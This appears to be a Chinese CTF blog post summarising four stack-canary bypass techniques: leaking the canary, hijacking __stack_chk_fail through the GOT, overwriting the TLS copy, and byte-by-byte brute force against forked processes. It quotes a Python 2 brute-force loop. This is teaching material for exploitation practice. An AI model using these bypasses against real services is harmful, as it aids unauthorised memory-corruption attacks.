+++
date = '2026-12-05T13:55:58+08:00'
draft = false
title = 'Canary处理逻辑'
tags = ["canary"]
categories = ["CTF"]
summary = ""
+++

## 方案一：泄露栈中的 Canary

Canary 设计为以字节 `\x00` 结尾，本意是为了保证 Canary 可以截断字符串。 泄露栈中的 Canary 的思路是覆盖 Canary 的低字节，来打印出剩余的 Canary 部分。 这种利用方式需要存在合适的输出函数，并且可能需要第一溢出泄露 Canary，之后再次溢出控制执行流程。

## 方案二：劫持__stack_chk_fail 函数

已知 Canary 失败的处理逻辑会进入到 `__stack_chk_fail`ed 函数，`__stack_chk_fail`ed 函数是一个普通的延迟绑定函数，可以通过修改 GOT 表劫持这个函数。

## 方案三：覆盖 TLS 中储存的 Canary 值

已知 Canary 储存在 TLS 中，在函数返回前会使用这个值进行对比。当溢出尺寸较大时，可以同时覆盖栈上储存的 Canary 和 TLS 储存的 Canary 实现绕过。

## 方案四：one-by-one 爆破 Canary

对于 Canary，虽然每次进程重启后的 Canary 不同 (相比 GS，GS 重启后是相同的)，但是同一个进程中的不同线程的 Canary 是相同的， 并且 通过 fork 函数创建的子进程的 Canary 也是相同的，因为 fork 函数会直接拷贝父进程的内存。我们可以利用这样的特点，彻底逐个字节将 Canary 爆破出来。 在著名的 offset2libc 绕过 linux64bit 的所有保护的文章中，作者就是利用这样的方式爆破得到的 Canary: 这是爆破的 Python 代码:

```python
print "[+] Brute forcing stack canary "  

start = len(p) 
stop = len(p)+8  

while len(p) < stop:
    for i in xrange(0,256):
        res = send2server(p + chr(i))
           
        if res != "":
            p = p + chr(i)         
            #print "\t[+] Byte found 0x%02x" % i
            break       
            
        if i == 255:         
            print "[-] Exploit failed"        
            sys.exit(-1)  
            
canary = p[stop:start-1:-1].encode("hex") 
print "   [+] SSP value is 0x%s" % canary
```
